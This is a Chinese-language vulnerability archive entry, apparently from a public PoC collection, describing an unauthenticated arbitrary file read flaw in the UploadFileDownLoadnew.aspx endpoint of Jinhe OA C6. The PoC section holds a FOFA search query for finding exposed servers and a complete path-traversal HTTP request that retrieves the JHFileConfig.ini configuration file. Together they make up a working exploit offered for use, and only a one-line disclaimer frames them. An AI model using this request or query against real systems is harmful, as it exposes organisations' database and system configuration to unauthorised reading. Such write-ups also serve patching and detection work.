---
title: 金和OA_C6_UploadFileDownLoadnew存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 金和
product: 金和OA
published: '2024-07-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7415.html
biupoc_url: https://poc.biu.life/ti/NAJjMlWE2svlp1egJ1Yzzm9yJKP4IgogvUgmBgafaDX7kZ1jVUGyI8Iw2s0mpPqUwPqohqoDv9HRRfAvWaBAWNF1PledNqNYkTkmk269VPXx6qAoXwAyFtG3
references:
- https://www.ddpoc.com/DVB-2024-7415.html
---

# 金和OA_C6_UploadFileDownLoadnew存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NAJjMlWE2svlp1egJ1Yzzm9yJKP4IgogvUgmBgafaDX7kZ1jVUGyI8Iw2s0mpPqUwPqohqoDv9HRRfAvWaBAWNF1PledNqNYkTkmk269VPXx6qAoXwAyFtG3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：金和OA
- **收录日期**：2024-07-06
- **PoC 状态**：Public

## 描述

金和OA是一款集协同办公管理、人力资源管理、项目管理、客户关系管理、企业目标管理、费用管理等多个业务范围于一体的管理平台。金和OA C6UploadFileDownLoadnew.aspx接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。

## PoC

```http
## 金和OA_C6_UploadFileDownLoadnew存在任意文件读取漏洞



金和OA C6 UploadFileDownLoadnew.aspx接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。



## fofa



```

body="JHSoft.Web.AddMenu" || app="金和网络-金和OA"

```



## poc



```

GET /c6/JHSoft.Web.CustomQuery/UploadFileDownLoadnew.aspx/?FilePath=../Resource/JHFileConfig.ini HTTP/1.1

Host: 

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate, br

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```



![image-20240702215558016](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407022155071.png)
```

独立文件：[`pocs/2024/2024_金和oa-c6-uploadfiledownloadnew存在任意文件读取漏洞.http`](../../pocs/2024/2024_金和oa-c6-uploadfiledownloadnew存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7415.html
